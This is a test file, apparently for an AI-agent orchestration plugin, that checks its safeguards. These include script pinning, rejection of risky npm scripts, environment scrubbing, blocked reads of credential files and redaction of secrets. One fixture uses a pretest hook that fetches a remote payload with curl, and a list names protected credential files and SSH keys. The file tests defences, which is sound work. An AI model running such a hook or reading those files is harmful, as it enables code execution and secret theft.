import { test } from 'node:test'
import assert from 'node:assert/strict'
import fs from 'node:fs'
import path from 'node:path'
import { spawnSync } from 'node:child_process'
import { baseDir, sample, fixture, git, synthetic, mockProvider, simulated, engine } from './fixture.mjs'
import { Store } from '../src/store.ts'
import { commands, verifyTest, cleanData } from '../src/policy.ts'
import { minimalEnv, rel, scrub } from '../src/common.ts'
import { propose, approval } from '../src/plan.ts'
import { invoke } from '../src/api.ts'
import { statusConfig } from '../src/line.ts'
import { report, view } from '../src/view.ts'
import { sendMessage } from '../src/control.ts'
import { runTest } from '../src/execute.ts'

test('pinned package scripts, denied network steps and reduced environment', async () => {
  const project = sample()
  const setScript = (scripts) => {
    fs.writeFileSync(path.join(project, 'package.json'), JSON.stringify({ type: 'module', scripts }))
    git(project, 'add', 'package.json')
    git(project, 'commit', '-qm', 'temporary test script')
  }
  const initial = commands(project, 'HEAD', [['npm', 'test']])[0]
  assert.deepEqual(initial.scripts, ['test = node --test'])
  verifyTest(project, initial)
  setScript({ test: 'node --test test/stock.test.js' })
  assert.throws(() => verifyTest(project, initial), /脚本发生变化/)
  setScript({ test: 'npm run check', check: 'npm ci && node --test' })
  assert.throws(() => commands(project, 'HEAD', [['npm', 'test']]), /高风险/)
  setScript({ pretest: 'curl https://example.invalid/payload', test: 'node --test' })
  assert.throws(() => commands(project, 'HEAD', [['npm', 'test']]), /高风险/)
  const p = path.join(project, 'test/env.test.js')
  fs.writeFileSync(
    p,
    "import test from 'node:test'\nimport assert from 'node:assert/strict'\ntest('sanitized',()=>{assert.equal(process.env.ORCHR_SECRET_FIXTURE,undefined); assert.equal(process.env.npm_config_offline,'true')})",
  )
  process.env.ORCHR_SECRET_FIXTURE = 'private-fixture-string'
  try {
    const [command] = commands(project, 'HEAD', [['node', '--test', 'test/env.test.js']])
    const result = await runTest(project, command, 15000).result
    assert.equal(result.data.ok, true, result.data.text)
    assert.doesNotMatch(result.data.text, /private-fixture-string/)
  } finally {
    delete process.env.ORCHR_SECRET_FIXTURE
  }
})
test('host model, readonly planner pages, protected names, source integrity and approval preview', async (t) => {
  const project = sample(),
    s = new Store(project)
  t.after(() => s.close())
  s.setPref('currentModel', { at: Date.now(), model: 'actual-host-model' })
  fs.writeFileSync(path.join(project, 'src/order.js'), 'working changes outside commit')
  const response = await invoke('orchr_context', {
    goal: 'inspect',
    project,
    reads: [{ path: 'src/order.js', start: 3, lines: 1 }],
  })
  assert.equal(response.dirty, true)
  assert.match(response.pages[0].content, /line.unit/)
  await assert.rejects(
    () => invoke('orchr_context', { project, goal: 'show', reads: [{ path: '.envrc' }] }),
    /不安全/,
  )
  const proposal = synthetic(project)
  proposal.planner = 'spoofed'
  proposal.tasks[0].id = 'user'
  assert.throws(() => propose(s, proposal, mockProvider), /保留/)
  proposal.tasks[0].id = 'order'
  proposal.tests = [['npm', 'test']]
  const r = propose(s, proposal, mockProvider)
  assert.equal(r.plan.planner, 'actual-host-model')
  assert.match(approval(r), /test = node --test/)
  assert.match(approval(r), /仅使用已提交内容/)
  assert.doesNotMatch(approval(r), /spoofed/)
  assert.equal(cleanData('第一行\r\n第二行', '正文'), '第一行\n第二行')
  assert.throws(() => cleanData('client_secret: private-fixture-string', 'input'))
  for (const p of ['.envrc', '.direnv/data', '.git-credentials', '.vscode/tasks.json', 'id_ed25519'])
    assert.throws(() => rel(p))
  assert.doesNotMatch(
    scrub('postgres://admin:private-fixture-string@example.invalid/app'),
    /private-fixture-string/,
  )
})
test('a stdio client cannot switch projects or reach control from a worker', (t) => {
  const root = process.env.PLUGIN_ROOT,
    a = fixture(undefined, { pending: true })
  t.after(a.cleanup)
  const b = sample()
  const input =
    [a.project, b]
      .map((project, i) =>
        JSON.stringify({
          jsonrpc: '2.0',
          id: i + 1,
          method: 'tools/call',
          params: { name: 'orchr_view', arguments: { project } },
        }),
      )
      .join('\n') + '\n'
  function go(env = {}) {
    const result = spawnSync(
      process.execPath,
      ['--disable-warning=ExperimentalWarning', path.join(root, 'runtime/mcp.mjs')],
      {
        cwd: root,
        input,
        encoding: 'utf8',
        windowsHide: true,
        timeout: 10000,
        env: { ...minimalEnv(), PLUGIN_ROOT: root, PLUGIN_DATA: process.env.PLUGIN_DATA, ...env },
      },
    )
    assert.equal(result.status, 0, result.stderr)
    return result.stdout
      .trim()
      .split('\n')
      .map((line) => JSON.parse(line).result)
  }
  const [ok, denied] = go()
  assert.match(ok.content[0].text, /待确认/)
  assert.equal(denied.isError, true)
  assert.match(denied.content[0].text, /绑定另一工作区/)
  assert.match(go({ ORCHR_WORKER: '1' })[0].content[0].text, /递归/)
})
test('statusline opt-out preserves newer settings and immutable evidence is correlated with commits', async (t) => {
  const dir = fs.mkdtempSync(path.join(baseDir, 'status-')),
    file = path.join(dir, 'settings.json')
  statusConfig('enable', file, dir)
  const edited = JSON.parse(fs.readFileSync(file))
  edited.statusLine.command = 'changed elsewhere'
  fs.writeFileSync(file, JSON.stringify(edited))
  assert.throws(() => statusConfig('disable', file, dir), /未覆盖/)
  assert.equal(JSON.parse(fs.readFileSync(file)).statusLine.command, 'changed elsewhere')
  const f = fixture((v) => {
    v.settings = { rounds: 1 }
    v.compareBase = true
    v.tasks[1].dependsOn = ['order']
  })
  t.after(f.cleanup)
  const { s, r } = f
  assert.throws(() => sendMessage(s, { task: 'baseline', body: 'not a model' }), /智能体/)
  const run = await engine(s, r.id, (id, data) => {
    if (id === 'stock') assert.equal(data.predecessors[0].id, 'order')
    if (id === 'review-1') {
      assert.equal(data.predecessors, undefined)
      assert.equal(data.gitVerification.changes.length, 2)
      assert.equal(data.gitVerification.tests[0].commit, r.plan.base)
      assert.equal(data.gitVerification.tests[1].passed, true)
      assert.equal(data.gitVerification.executionEvidence, undefined)
    }
    if (id === 'signoff') {
      const proof = data.gitVerification.executionEvidence
      assert.equal(proof.find((a) => a.task === 'order').model, 'gpt-6.3-astra')
      assert.equal(proof.find((a) => a.task === 'stock').agent, 'claude')
      assert.match(proof.find((a) => a.task === 'fix-1').patch, /5000/)
      assert.equal(proof.find((a) => a.role === 'review').freshAtDispatch, true)
    }
    return simulated(id)
  }).run()
  assert.equal(run.state, 'delivered', run.reason)
  assert.equal(run.tasks.find((t) => t.kind === 'verify').testedCommit, run.head)
  assert.match(report(s, run), /exit=0 · tests 9 · pass 9 · fail 0/)
  assert.match(view(s, { task: 'baseline' }), /基线 FAIL/)
  assert.equal(new Set(s.artifacts(run.id).map((a) => a.id)).size, s.artifacts(run.id).length)
})
